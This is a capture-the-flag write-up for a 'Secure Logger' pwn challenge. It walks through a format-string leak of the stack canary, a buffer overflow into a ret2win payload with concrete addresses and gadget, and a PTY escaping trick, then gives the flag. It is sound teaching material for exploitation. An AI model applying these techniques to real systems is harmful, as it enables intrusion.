# NERDSLAB Secure Logger v1.0 — pwn writeup

Challenge: `nc pwn.labs.nerdslab.in 9005`
Binary: `challenge` (ELF64, dynamically linked).

## Protections (checksec)

```
Arch:    amd64-64-little
RELRO:   Partial RELRO
Stack:   Canary found
NX:      enabled
PIE:     No PIE (0x400000)
```

So we have a fixed code layout (no PIE), NX is on, and there is a stack
canary. We need to leak the canary and do a ret2win to the helpful
`print_flag` function which opens `/srv/flag.txt` and prints its contents.

## Vulnerabilities in `run()`

```c
char log[0x90];       // rbp-0x90
char cmd[0x48];       // rbp-0x50 (48 bytes before the canary at rbp-0x8)

fgets(log, 0x40, stdin);
log[strcspn(log, "\n")] = 0;
printf("Log entry: ");
printf(log);          // <-- 1) format string (echoes your input)
putchar('\n');

printf("Command: ");
read(0, cmd, 0x100);  // <-- 2) 0x100 > 0x48: stack buffer overflow
```

`main` also prints `print_flag`'s address, but since PIE is disabled that
address (`0x401276`) is a constant so the leak is a decoy — the useful
leak is the **stack canary** via the format-string bug.

## Plan

1. First input — format string. The canary on the stack is reachable
   from `printf`'s variadic argument slot `%23$p`. We send
   `AAAA.%23$p.BBBB` and parse the canary out of the echoed line.

2. Second input — stack overflow. The layout from the base of `cmd` is:

   ```
   [rbp-0x50 .. rbp-0x8)   0x48 bytes of cmd buffer
   [rbp-0x8  .. rbp)       stack canary
   [rbp      .. rbp+8)     saved rbp
   [rbp+8    .. rbp+0x10)  saved return address
   ```

   So we write:

   - `b"A" * 0x48`
   - `p64(canary)`            — preserve the cookie
   - `p64(0xdeadbeef...)`     — dummy saved rbp
   - `p64(0x40101a)`          — `ret` gadget from `_init` (alignment)
   - `p64(0x401276)`          — `print_flag`

## PTY / cooked-mode caveat

The remote service runs inside a PTY in canonical mode. That means bytes
such as `0x1a` (`^Z`, `VSUSP`), `0x04` (`^D`, `VEOF`), `0x7f`
(`VERASE`), `0x15` (`^U`, `VKILL`), etc. are **eaten or transformed by
the line discipline** before they ever reach `read(2)`.

Fix: escape every such special byte with `0x16` (`^V`, `VLNEXT`). When
the kernel sees `VLNEXT` it passes the next byte through verbatim, so
`\x16\x1a` in the wire stream results in a single `\x1a` byte arriving
at the process. We also have to terminate the payload with a newline so
that the kernel flushes the line to `read()`.

## Flag

```
defcon{c4n4ry_l34k3d_v14_f0rm4t_str1ng}
```

## Files

- `challenge` — provided binary.
- `exploit.py` — full pwntools exploit (local and remote).

Run it with:

```bash
python3 exploit.py            # against a local ./challenge
python3 exploit.py REMOTE     # against pwn.labs.nerdslab.in:9005
```
